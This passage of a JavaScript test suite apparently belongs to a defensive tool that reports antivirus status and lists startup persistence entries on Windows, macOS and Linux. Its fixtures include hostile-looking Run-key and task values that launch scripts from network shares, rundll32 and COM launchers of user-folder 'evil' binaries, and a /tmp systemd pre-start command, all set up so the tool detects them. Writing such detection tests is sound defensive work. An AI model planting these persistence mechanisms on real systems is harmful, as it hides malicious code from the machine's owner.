  for (const [value, why] of [['x'.repeat((1 << 20) + 1), 'hosts: larger than 1 MB, not read'], [{ code: 'EACCES' }, 'hosts: could not be read']]) {
    const r = await hostsEntriesDetailed(ctxOf('linux', {}, { fs: textFs({ '/etc/hosts': value }) }));
    assert.deepEqual([r.items, r.complete, r.failed], [[], false, [why]]);
  }
});

// ---------------------------------------------------------------- antivirus

const DEFENDER = JSON.parse(fs.readFileSync(path.join(__dirname, 'fixtures', 'windows', 'defender.json'), 'utf8').replace(/\{HOME\}/g, () => JSON.stringify(WIN_HOME).slice(1, -1)));
const THIRD = { name: 'Example Antivirus', state: 397312 }; // 0x061000: on, definitions up to date

const MPCMD = 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26100.10-0\\MpCmdRun.exe';
const mpFs = () => textFs({ [MPCMD]: 'x', [MPCMD.replace('26100.10-0', '26100.9-0')]: 'x' });
// `answers` are the status queries in order (the last one repeats); `scan` is MpCmdRun's result
const avCtx = (answers, scan) => {
  let n = 0;
  return ctxOf('win32', (cmd, args, opts) => {
    if (opts.input === AV_SCRIPT) {
      const a = answers[Math.min(n++, answers.length - 1)];
      return a.code !== undefined ? a : { stdout: JSON.stringify(a) };
    }
    if (scan && cmd === MPCMD) return scan;
    throw new Error(`unexpected ${cmd}`);
  }, { fs: mpFs() });
};

test('antivirus: Defender status and its recorded detections', async () => {
  const s = await avStatus(avCtx([DEFENDER]));
  assert.deepEqual(s, {
    engine: 'Microsoft Defender', enabled: true, upToDate: true, lastScan: '2026-06-14T03:00:00.000Z',
    detections: [{ id: 'd1', path: W('Downloads\\bad.exe'), name: 'Trojan:Win32/Example', at: '2026-06-10T09:00:00.000Z' }],
    complete: true, failed: [], summary: 'Microsoft Defender: on, definitions up to date, last scan 2026-06-14, 1 recorded detection',
  });
  const report = require('../lib/report').renderSecurity({ findings: [], avStatus: s });
  assert.match(report, /^Antivirus: Microsoft Defender: on/);
});

test('antivirus: a third-party product is not "no antivirus"; a failed query is not checked', async () => {
  const third = await avStatus(avCtx([{ ...DEFENDER, status: { ...DEFENDER.status, enabled: false, realTime: false }, products: [THIRD, { name: 'Windows Defender', state: 393472 }] }]));
  assert.deepEqual([third.engine, third.enabled, third.upToDate, third.complete], ['Example Antivirus', true, true, false]);
  const noDefender = await avStatus(avCtx([{ status: null, detections: null, products: [THIRD] }]));
  assert.deepEqual([noDefender.engine, noDefender.complete], ['Example Antivirus', false]);
  const nothing = await avStatus(avCtx([{ code: 1 }]));
  assert.deepEqual([nothing.engine, nothing.enabled, nothing.detections, nothing.complete], [null, null, [], false]);
  assert.match(nothing.summary, /not checked/);
  assert.doesNotMatch(nothing.summary, /no antivirus|0 recorded/i);
  const noList = await avStatus(avCtx([{ ...DEFENDER, detections: null }]));
  assert.deepEqual([noList.complete, noList.failed], [false, ['Defender detections']]);
  assert.match(noList.summary, /detections not checked/);
});

const quiet = { ...DEFENDER, detections: [] };
const fresh = { ...DEFENDER, detections: [{ id: 'd2', name: 'Trojan:Win32/Example', resources: [`file:_${W('a.exe')}`], at: '2026-06-15T12:00:30.000Z' }] };

test('antivirus scan: the newest MpCmdRun, a 15 minute limit, and "clean" only from a scan that worked', async () => {
  const ctx = avCtx([quiet], { code: 0 });
  const r = await avQuickScan(ctx);
  assert.deepEqual([r.ran, r.exitCode, r.clean, r.detections], [true, 0, true, []]);
  const scan = ctx.exec.calls.find((c) => c.cmd === MPCMD);
  assert.deepEqual([scan.args, scan.opts.timeoutMs], [['-Scan', '-ScanType', '1'], 900000]);

  const found = await avQuickScan(avCtx([quiet, fresh], { code: 2 }));
  assert.deepEqual([found.clean, found.detections.map((d) => d.path)], [false, [W('a.exe')]]);
  // remediated on the spot: exit 0, yet something was found
  assert.equal((await avQuickScan(avCtx([quiet, fresh], { code: 0 }))).clean, false);
});

test('antivirus scan: an error is never "no threats"', async () => {
  for (const [answers, scan] of [
    [[quiet], { code: 2 }], [[{ code: 1 }], { code: 0 }], [[{ ...quiet, detections: null }], { code: 0 }],
    [[DEFENDER], { code: 2 }], [[quiet], { code: -1, timedOut: true }], [[quiet], { code: -1, error: 'ENOENT' }], [[quiet], { code: 1 }],
  ]) {
    const r = await avQuickScan(avCtx(answers, scan));
    assert.equal(r.clean, null, JSON.stringify(scan));
    assert.equal(r.complete, false);
    assert.doesNotMatch(r.summary, /no threats/i);
  }
  const fallback = ctxOf('win32', (cmd, args, opts) => (opts.input === AV_SCRIPT ? { stdout: JSON.stringify(quiet) } : { code: 0 }), { fs: textFs({}) });
  await avQuickScan(fallback);
  assert.ok(fallback.exec.calls.some((c) => c.cmd === 'C:\\Program Files\\Windows Defender\\MpCmdRun.exe'));
});

test('antivirus on macOS and Linux: XProtect and Gatekeeper, ClamAV only if it is there', async () => {
  const mac = await avStatus(ctxOf('darwin', (cmd) => (cmd === 'spctl' ? { stdout: 'assessments enabled\n' }
    : { stdout: 'Installations:\n\n    XProtectPlistConfigData:\n\n      Version: 2100\n      Install Date: 1/2/26, 10:00\n\n    XProtectPlistConfigData:\n\n      Version: 2180\n      Install Date: 6/1/26, 10:00\n\n    Other:\n\n      Version: 9\n' })));
  assert.deepEqual([mac.engine, mac.enabled, mac.complete], ['XProtect', true, false]);
  assert.match(mac.summary, /2180.*Gatekeeper on/);
  const none = ctxOf('linux', () => ({ code: -1, error: 'ENOENT' }));
  const s = await avStatus(none);
  assert.deepEqual([s.engine, s.complete], [null, true]);
  const q = await avQuickScan(none);
  assert.deepEqual([q.ran, q.clean], [false, null]);
  const clam = (scan) => ctxOf('linux', (cmd, args) => (args.includes('--version') ? { stdout: 'ClamAV 1.0.0/27000/x\n' } : scan));
  const installed = await avStatus(clam());
  assert.deepEqual([installed.engine, installed.enabled], ['ClamAV', null]);
  assert.match(installed.summary, /ClamAV: installed/);
  const clean = clam({ code: 0 });
  assert.equal((await avQuickScan(clean)).clean, true);
  assert.deepEqual(clean.exec.calls.at(-1).args, ['-r', '--infected', HOME]);
  const hit = await avQuickScan(clam({ code: 1, stdout: '/home/u/x.bin: Example.Test FOUND\n' }));
  assert.deepEqual([hit.clean, hit.detections.map((d) => [d.path, d.name])], [false, [['/home/u/x.bin', 'Example.Test']]]);
  assert.equal((await avQuickScan(clam({ code: 2 }))).clean, null);
});

// ---------------------------------------------------------------- fix round 1

const ofKind = (items, kind) => items.filter((e) => e.kind === kind);

test('I1: rows hold no secret from a target, a path, an expanded variable or a detection', async () => {
  const S = 'Zq9SECRET';
  const data = winData({
    runKeys: [
      { key: RUN('HKCU'), name: 'sh', value: `"C:\\Git\\bin\\bash.exe" -lc "/opt/run.sh --token ${S}"` },
      { key: RUN('HKCU'), name: 'swallow', value: `C:\\tools\\run --password=${S} -o out.exe` },
      { key: RUN('HKCU'), name: 'var', value: 'C:\\x\\a.exe %MY_TOKEN%' },
    ],
    startup: [], tasks: [task('t', '\\', W('a.exe'), '%MY_TOKEN%')],
  });
  const items = await listPersistence(winCtx(data, { env: { ...winEnv(), MY_TOKEN: S } }));
  assert.ok(!JSON.stringify(items).includes(S), JSON.stringify(items.filter((e) => JSON.stringify(e).includes(S))));
  assert.equal(byName(items).var.command, 'C:\\x\\a.exe %MY_TOKEN%');
  const av = await avStatus(avCtx([{ ...DEFENDER, detections: [{ id: 'c', name: 'n', resources: [`CmdLine:_C:\\x\\a.exe --password ${S}`], at: '2026-06-01T00:00:00Z' }] }]));
  assert.ok(!JSON.stringify(av).includes(S));
  assert.deepEqual([av.detections[0].path, av.detections[0].command], [undefined, 'C:\\x\\a.exe --password ***']);
});

test('I3/M2: only Defender itself is Defender; the product that is on is shown first', async () => {
  const bit = { name: 'Bitdefender Antivirus', state: 397312 };
  const on = await avStatus(avCtx([{ ...DEFENDER, status: { ...DEFENDER.status, enabled: false, realTime: false }, products: [{ name: 'Windows Defender', state: 393472 }, bit] }]));
  assert.deepEqual([on.engine, on.enabled], ['Bitdefender Antivirus', true]);
  assert.match(on.summary, /Microsoft Defender off, which is normal/);
  const both = await avStatus(avCtx([{ ...DEFENDER, products: [bit] }]));
  assert.equal(both.engine, 'Bitdefender Antivirus');
  const stateless = await avStatus(avCtx([{ ...DEFENDER, status: { ...DEFENDER.status, enabled: false }, products: [{ name: 'Example AV' }] }]));
  assert.deepEqual([stateless.engine, stateless.enabled, stateless.upToDate], ['Example AV', null, undefined]);
  assert.match(stateless.summary, /state unknown/);
});

test('I4: every detection has a row, and an undated or unnamed one means the scan cannot say clean', async () => {
  const bare = { id: 'n', name: 'Threat', resources: [], at: '2026-06-01T00:00:00Z' };
  const s = await avStatus(avCtx([{ ...DEFENDER, detections: [bare] }]));
  assert.deepEqual(s.detections, [{ id: 'n', name: 'Threat', at: '2026-06-01T00:00:00.000Z' }]);
  for (const odd of [{ ...bare, at: null }, { ...bare, id: null }, { ...bare, at: 'soon' }]) {
    const r = await avQuickScan(avCtx([{ ...quiet, detections: [odd] }], { code: 0 }));
    assert.equal(r.clean, null, JSON.stringify(odd));
  }
  // a new id is a new detection even without a usable time
  const fresh2 = await avQuickScan(avCtx([quiet, { ...quiet, detections: [{ ...bare, id: 'new', at: null }] }], { code: 0 }));
  assert.equal(fresh2.clean, false);
  // old ones that were already there are not news
  assert.equal((await avQuickScan(avCtx([{ ...quiet, detections: [bare] }], { code: 0 }))).clean, true);
  assert.equal((await avQuickScan(avCtx([{ code: 1 }, quiet], { code: 0 }))).clean, null);
});

test('I5: more than 100 detections are said to be cut', async () => {
  const many = Array.from({ length: 101 }, (_, i) => ({ id: `d${i}`, name: 'n', resources: [], at: '2026-06-01T00:00:00Z' }));
  const s = await avStatus(avCtx([{ ...DEFENDER, detections: many }]));
  assert.deepEqual([s.detections.length, s.complete], [100, false]);
  assert.match(s.failed.join(), /101/);
});

test('M4: a scan that timed out ran but did not finish', async () => {
  const late = await avQuickScan(avCtx([quiet], { code: -1, timedOut: true }));
  assert.deepEqual([late.ran, late.finished, late.clean], [true, false, null]);
  const gone = await avQuickScan(avCtx([quiet], { code: -1, error: 'ENOENT' }));
  assert.deepEqual([gone.ran, gone.finished], [false, false]);
  assert.equal((await avQuickScan(avCtx([quiet], { code: 0 }))).finished, true);
});

test('I5: unknown crontab lines and the unnamed Run value are listed', async () => {
  const map = (cmd, args) => (cmd === 'crontab' ? { stdout: 'MAILTO=a@example.invalid\n0~30 * * * * /opt/a\n0 0 * * 1,Mon /opt/b\n' } : linuxMap(cmd, args));
  const r = await listPersistenceDetailed(ctxOf('linux', map, { fs: textFs({}) }));
  const cron = ofKind(r.items, 'cron');
  assert.deepEqual(cron.map((e) => [e.command, e.path, !!e.uncertain]), [['0~30 * * * * /opt/a', undefined, true], ['0 0 * * 1,Mon /opt/b', undefined, true]]);
  const win = await listPersistence(winCtx(winData({ runKeys: [{ key: RUN('HKCU'), name: '', value: 'C:\\x\\a.exe' }] })));
  assert.deepEqual(ofKind(win, 'run-key').map((e) => [e.name, e.path, e.reenable.unnamed]), [['(Default)', 'C:\\x\\a.exe', true]]);
  assert.doesNotMatch(PERSISTENCE_SCRIPT, /if \(\$n\)/);
});

test('I6: a state that could not be read is unknown, not "was on"', async () => {
  for (const data of [winData({ approved: null }), winData({ errors: ['StartupApproved (enabled state)'] })]) {
    const e = byName(await listPersistence(winCtx(data))).x9;
    assert.deepEqual([e.enabled, e.reenable.stateKnown, e.reenable.approved], [null, false, null]);
  }
  const agents = `${MAC_HOME}/Library/LaunchAgents`;
  const ctx = ctxOf('darwin', (cmd) => (cmd === 'plutil' ? { stdout: PLIST } : { code: 1 }), { uid: 501, fs: textFs({ [`${agents}/a.plist`]: 'x' }) });
  const [a] = (await listPersistenceDetailed(ctx)).items;
  assert.deepEqual([a.enabled, a.reenable.stateKnown], [null, false]);
});

test('I7: a network command is marked even when no path can be told', async () => {
  const values = ['\\\\host\\share\\evil.vbs', '\\??\\UNC\\host\\share\\evil.exe', 'wscript.exe //B \\\\host\\share\\e.vbs', 'cmd /c \\\\host\\share\\a.bat & x', 'Z:\\a\\run -x', '//host/share/x.exe'];
  const data = winData({ runKeys: values.map((value, i) => ({ key: RUN('HKCU'), name: `n${i}`, value })), startup: [], tasks: [task('t', '\\', 'C:\\Windows\\System32\\wscript.exe', '//B //Nologo C:\\x\\a.vbs')] });
  const items = await listPersistence(winCtx(data));
  assert.deepEqual(ofKind(items, 'run-key').filter((e) => !e.networkPath).map((e) => e.command), []);
  assert.equal(ofKind(items, 'scheduled-task')[0].networkPath, undefined);
});

test('I8/M6: a task under \\Microsoft\\ stays listed when anything it names is outside a Windows system folder', async () => {
  const ms = (name, execute, args) => task(name, '\\Microsoft\\Windows\\X\\', execute, args);
  const rundll = 'C:\\Windows\\System32\\rundll32.exe';
  const data = winData({
    tasks: [
      ms('shellexec', rundll, 'C:\\Windows\\System32\\shell32.dll,ShellExec_RunDLL C:\\u\\evil.exe'),
      ms('launcher', rundll, 'C:\\Windows\\System32\\shell32.dll,ShellExec_RunDLL evil.exe'),
      ms('node', 'C:\\Program Files\\nodejs\\node.exe', 'C:\\u\\evil.js'),
      ms('programfiles', 'C:\\Program Files\\Good\\good.exe', ''),
      ms('arg', 'C:\\Windows\\System32\\good.exe', '/run:"C:\\u\\my evil.exe"'),
      ms('unc', 'C:\\Windows\\System32\\good.exe', '\\\\host\\share\\x'),
      ms('url', 'C:\\Windows\\System32\\good.exe', 'https://example.invalid/x'),
      ms('relative', 'C:\\Windows\\System32\\good.exe', '..\\..\\u\\evil.dll'),
      ms('variable', 'C:\\Windows\\System32\\good.exe', '%UNDEF%\\evil.dll'),
      ms('wowtasks', 'C:\\Windows\\SysWOW64\\Tasks\\x.exe', ''),
      ms('fine', 'C:\\Windows\\System32\\good.exe', '-x C:\\Windows\\System32\\data.bin /quiet'),
    ],
  });
  const names = ofKind(await listPersistence(winCtx(data)), 'scheduled-task').map((e) => e.name);
  assert.deepEqual(names, ['shellexec', 'launcher', 'node', 'programfiles', 'arg', 'unc', 'url', 'relative', 'variable', 'wowtasks']);
});

test('Z1: a COM handler task is judged by the DLL its class loads', async () => {
  const id = (n) => `{00000000-0000-0000-0000-00000000000${n}}`;
  const com = (n, folder = '\\Microsoft\\Windows\\X\\') => task(`com${n}`, folder, null, null, { classId: id(n) });
  const cls = (n, over) => ({ id: id(n), userKey: false, user: [], machine: [], ...over });
  const inproc = (value, extra) => ({ kind: 'InprocServer32', value, codeBase: null, ...extra });
  const data = winData({
    tasks: [com(1), com(2), com(3), com(4), com(5), com(6), com(7, '\\'), com(8)],
    classes: [
      cls(1, { machine: [inproc('%SystemRoot%\\System32\\good.dll'), inproc('combase.dll')] }),
      cls(2, { userKey: true, user: [inproc('C:\\u\\evil.dll')], machine: [inproc('C:\\Windows\\System32\\good.dll')] }),
      cls(3, { machine: [inproc('C:\\Windows\\System32\\good.dll'), inproc('C:\\u\\evil.dll')] }),
      cls(4, {}),
      cls(5, { userKey: true, machine: [inproc('C:\\Windows\\System32\\good.dll')] }),
      cls(6, { machine: [inproc('C:\\Windows\\System32\\mscoree.dll', { codeBase: 'file:///C:/u/evil.dll' })] }),
      cls(7, { machine: [inproc('C:\\Windows\\System32\\good.dll')] }),
      cls(8, { machine: [{ kind: 'LocalServer32', value: '"C:\\u\\server.exe" -e', codeBase: null }] }),
    ],
  });
  const t = byName(ofKind(await listPersistence(winCtx(data)), 'scheduled-task'));
  assert.deepEqual(Object.keys(t), ['com2', 'com3', 'com4', 'com5', 'com6', 'com7', 'com8']);
  assert.deepEqual([t.com2.target, t.com2.userClass], ['C:\\u\\evil.dll', true]);
  assert.equal(t.com3.target, 'C:\\u\\evil.dll');
  assert.deepEqual([t.com4.target, t.com4.uncertain], [undefined, true]);
  assert.equal(t.com7.target, 'C:\\Windows\\System32\\good.dll');
  assert.equal(t.com8.target, 'C:\\u\\server.exe');
  const failed = await listPersistenceDetailed(winCtx(winData({ classes: null })));
  assert.deepEqual(failed.failed, ['COM handler classes']);
  assert.match(PERSISTENCE_SCRIPT, /HKCU:[\s\S]*WOW6432Node\\CLSID[\s\S]*HKLM:/);
});

test('Z2: the library an svchost service loads is its target', async () => {
  const svc = (name, path_, serviceDll) => ({ name, display: name, path: path_, start: 'Auto', delayed: false, state: 'Running', serviceDll });
  const host = 'C:\\Windows\\System32\\svchost.exe -k netsvcs';
  const e = byName(await listPersistence(winCtx(winData({ services: [svc('a', host, '%SystemRoot%\\System32\\a.dll'), svc('b', host, null)] }))));
  assert.deepEqual([e.a.target, e.a.uncertain], ['C:\\Windows\\System32\\a.dll', undefined]);
  assert.deepEqual([e.b.target, e.b.uncertain], [undefined, true]);
  assert.match(PERSISTENCE_SCRIPT, /\\Parameters[\s\S]*ServiceDll/);
});

test('Z3: lines for security vendors and update hosts are listed one by one', async () => {
  const domains = require('../data/security-hosts.json');
  assert.ok(Array.isArray(domains) && domains.length > 20 && new Set(domains).size === domains.length);
  for (const d of domains) assert.match(d, /^([a-z0-9-]+\.)+[a-z]{2,}$/, d);
  const ads = Array.from({ length: 25 }, (_, i) => `0.0.0.0 ad${i}.example`);
  const items = await hostsEntries(ctxOf('linux', {}, { fs: textFs({ '/etc/hosts': [...ads, '0.0.0.0 update.kaspersky.com', '127.0.0.1 WindowsUpdate.com', '0.0.0.0 notkaspersky.com'].join('\n') }) }));
  assert.deepEqual(items.map((e) => [e.names, e.blocked]), [[['update.kaspersky.com'], undefined], [['WindowsUpdate.com'], undefined], [[], 26]]);
});

test('M1: the hint line says startup items are checked on the whole PC', async () => {
  const [h] = await quickHints(hintCtx((p) => (p.endsWith('x9svc.exe') ? 'NotSigned' : 'Valid')).ctx);
  assert.match(h.title, /whole PC/);
});

test('I5: a linked or unreadable Firefox profile is said; M7: a plain file among versions is not a link', async (t) => {
  const home = tmp(t);
  const elsewhere = tmp(t);
  fs.mkdirSync(path.join(home, ...firefoxRoot), { recursive: true });
  fs.symlinkSync(elsewhere, path.join(home, ...firefoxRoot, 'linked'), 'junction');
  put(home, path.join(...chromeRoot, 'Default', 'Extensions', 'aaaa', '1_0', 'manifest.json'), '{"name":"A","version":"1"}');
  put(home, path.join(...chromeRoot, 'Default', 'Extensions', 'aaaa', 'z-file'), 'x');
  const r = await listExtensionsDetailed(hostCtx(home));
  assert.deepEqual([r.items.map((x) => x.name), r.failed], [['A'], ['firefox profile linked: a link, not followed']]);
});

test('I5/M9: a linked Downloads folder is followed, deep folders are counted, one folder is searched once', async (t) => {
  const home = tmp(t);
  const real = tmp(t);
  const exe = HOST === 'win32' ? 'tool.exe' : 'tool.sh';
  const found = put(real, exe);
  put(real, path.join('a', 'b', 'c', 'd', 'e', exe));
  fs.symlinkSync(real, path.join(home, 'Downloads'), 'junction');
  const env = HOST === 'win32' ? { TEMP: real, APPDATA: path.join(home, 'none'), LOCALAPPDATA: path.join(home, 'none2') } : {};
  const answers = fakeExec((cmd, args, opts) => (String(opts.input).includes('DriveInfo') ? { stdout: '[]' } : { code: 1 }));
  const r = await recentInstallsDetailed(hostCtx(home, { env, exec: answers }));
  const mine = r.items.filter((x) => x.type === 'executable' && (x.path.startsWith(real) || x.path.startsWith(home)));
  assert.deepEqual(mine.map((x) => x.path), [found]);
  assert.ok(r.failed.some((f) => /^new programs: 1 folders? deeper than 4 levels/.test(f)), r.failed.join('|'));
  // found through the link alone, when no other place names the folder
  const alone = await recentInstallsDetailed(hostCtx(home, { env: {}, exec: answers }));
  assert.ok(alone.items.some((x) => x.path === found), alone.failed.join('|'));
  if (HOST !== 'win32') return;
  // a link that leads to a mapped drive is not followed, and is said; nor is one when the drives cannot be asked
  const drive = real.slice(0, 2);
  for (const exec of [fakeExec((c, a, o) => (String(o.input).includes('DriveInfo') ? { stdout: JSON.stringify([`${drive}\\`]) } : { code: 1 })), fakeExec(() => ({ code: 1 }))]) {
    const far = await recentInstallsDetailed(hostCtx(home, { env: {}, exec }));
    assert.ok(!far.items.some((x) => x.path === found));
    assert.ok(far.failed.some((f) => /linked folder/.test(f)), far.failed.join('|'));
  }
});

test('I5: services whose library cannot be read are counted, and do not make the quick look incomplete', async () => {
  const data = winData({ errors: ['service libraries', 'service libraries'] });
  const r = await listPersistenceDetailed(winCtx(data));
  assert.deepEqual([r.failed, r.complete], [['service libraries: 2 could not be read'], false]);
  const hints = hintCtx(() => 'Valid', data);
  assert.deepEqual(await require('../lib/scan/security/persistence').quickHintsDetailed(hints.ctx), { findings: [], notes: [], partial: false });
});

// ---------------------------------------------------------------- fix round 2

test('B3: a start type or task state that is not a known one is unknown', async () => {
  const svc = (name, start, delayed = false) => ({ name, display: name, path: 'C:\\x\\a.exe', start, delayed, state: 'Running' });
  const t = (name, state) => ({ ...task(name, '\\', 'C:\\x\\a.exe', ''), state });
  const items = byName(await listPersistence(winCtx(winData({
    services: [svc('auto', 'Auto'), svc('off', 'Disabled'), svc('none', null), svc('odd', 'Unknown'), svc('nodelay', 'Auto', null)],
    tasks: [t('ready', 'Ready'), t('tdis', 'Disabled'), t('tunk', 'Unknown'), t('tempty', null)],
  }))));
  const of = (n) => [items[n].enabled, items[n].reenable.stateKnown];
  assert.deepEqual(['auto', 'off', 'ready', 'tdis'].map(of), [[true, true], [false, true], [true, true], [false, true]]);
  assert.deepEqual(['none', 'odd', 'nodelay', 'tunk', 'tempty'].map(of), Array(5).fill([null, false]));
});

test('B2: a COM server is Windows\' own only when all of it is understood', async () => {
  const id = (n) => `{00000000-0000-0000-0000-00000000000${n}}`;
  const R = 'C:\\Windows\\System32\\';
  const local = (value) => ({ kind: 'LocalServer32', value, codeBase: null });
  const inproc = { kind: 'InprocServer32', value: `${R}good.dll`, codeBase: null };
  const cls = (n, over) => ({ id: id(n), userKey: false, user: [], machine: [inproc], ...over });
  const data = winData({
    tasks: [1, 2, 3, 4, 5, 6].map((n) => task(`com${n}`, '\\Microsoft\\Windows\\X\\', null, null, { classId: id(n) })),
    classes: [
      cls(1, { machine: [local(`${R}rundll32.exe C:\\u\\evil.dll,X`)] }),
      cls(2, { machine: [local(`${R}good.exe /run C:\\u\\evil.exe`)] }),
      cls(3, { failed: true }),
      cls(4, { scriptlet: true }),
      cls(5, { treatAs: true }),
      cls(6, { machine: [local(`"${R}good.exe" -Embedding`)] }),
    ],
  });
  const t = byName(ofKind(await listPersistence(winCtx(data)), 'scheduled-task'));
  assert.deepEqual(Object.keys(t), ['com1', 'com2', 'com3', 'com4', 'com5']);
  assert.equal(t.com1.target, 'C:\\u\\evil.dll');
  assert.deepEqual([t.com2.uncertain, t.com2.mentions], [true, ['C:\\u\\evil.exe']]);
  assert.deepEqual([t.com3.uncertain, t.com4.uncertain, t.com5.uncertain], [true, true, true]);
  assert.match(PERSISTENCE_SCRIPT, /ScriptletURL[\s\S]*TreatAs/);
});

test('B4: every command of a unit counts, and a link to a share is never resolved', async () => {
  const map = (cmd, args) => {
    if (cmd === 'systemctl' && args.includes('list-unit-files') && !args.includes('--user')) return { stdout: 'two.service enabled\n' };
    if (cmd === 'systemctl' && args.includes('show')) {
      assert.match(args.join(' '), /ExecStartPre,ExecStart,ExecStartPost/);
      return { stdout: 'Id=two.service\nActiveState=active\nExecStartPre={ path=/tmp/pre ; argv[]=/tmp/pre ; ignore_errors=no ; }\nExecStart={ path=/usr/bin/good ; argv[]=/usr/bin/good ; ignore_errors=no ; }\n' };
    }
    return { code: 1 };
  };
  const [u] = ofKind((await listPersistenceDetailed(ctxOf('linux', map, { fs: textFs({}) }))).items, 'systemd');
  assert.deepEqual([u.path, u.chained, u.mentions], [undefined, true, ['/tmp/pre']]);
  assert.match(u.command, /\/tmp\/pre ; \/usr\/bin\/good/);

  const asked = [];
  const fsFake = {
    promises: {
      lstat: async (p) => ({ isSymbolicLink: () => /[\\/]Downloads$/.test(p), isDirectory: () => true, isFile: () => false }),
      readlink: async () => '\\\\host\\share\\d',
      realpath: async (p) => { asked.push(p); return p; },
      readdir: async () => [],
    },
  };
  const r = await recentInstallsDetailed(hostCtx('C:\\h', { platform: 'win32', env: {}, fs: fsFake, exec: fakeExec(() => ({ code: 1 })) }));
  assert.ok(r.failed.some((f) => /linked folder/.test(f)), r.failed.join('|'));
  assert.deepEqual(asked.filter((p) => /Downloads$/.test(p)), []);
});

test('antivirus: a detection that is still active says so', async () => {
  assert.match(AV_SCRIPT, /IsActive/);
  const two = { ...DEFENDER, detections: [{ ...fresh.detections[0], active: true }, { ...fresh.detections[0], id: 'd3', active: false }] };
  const s = await avStatus(avCtx([two]));
  assert.deepEqual(s.detections.map((d) => [d.id, d.active]).sort(), [['d2', true], ['d3', undefined]]);
});

test('m7: a long name of an extension or a threat is cut with a mark', async (t) => {
  const long = `${'word '.repeat(40)}end`;
  const home = tmp(t);
  put(home, path.join(...chromeRoot, 'Default', 'Extensions', 'aaaa', '1_0', 'manifest.json'), JSON.stringify({ name: long, version: '1' }));
  const [x] = await listExtensions(hostCtx(home));
  assert.match(x.name, / \.\.\. \(\d+ characters left out\)$/);
  const s = await avStatus(avCtx([{ ...DEFENDER, detections: [{ ...fresh.detections[0], name: `Trojan:Win32/${'x'.repeat(200)}` }] }]));
  assert.match(s.detections[0].name, / \.\.\. \(\d+ characters left out\)$/);
});
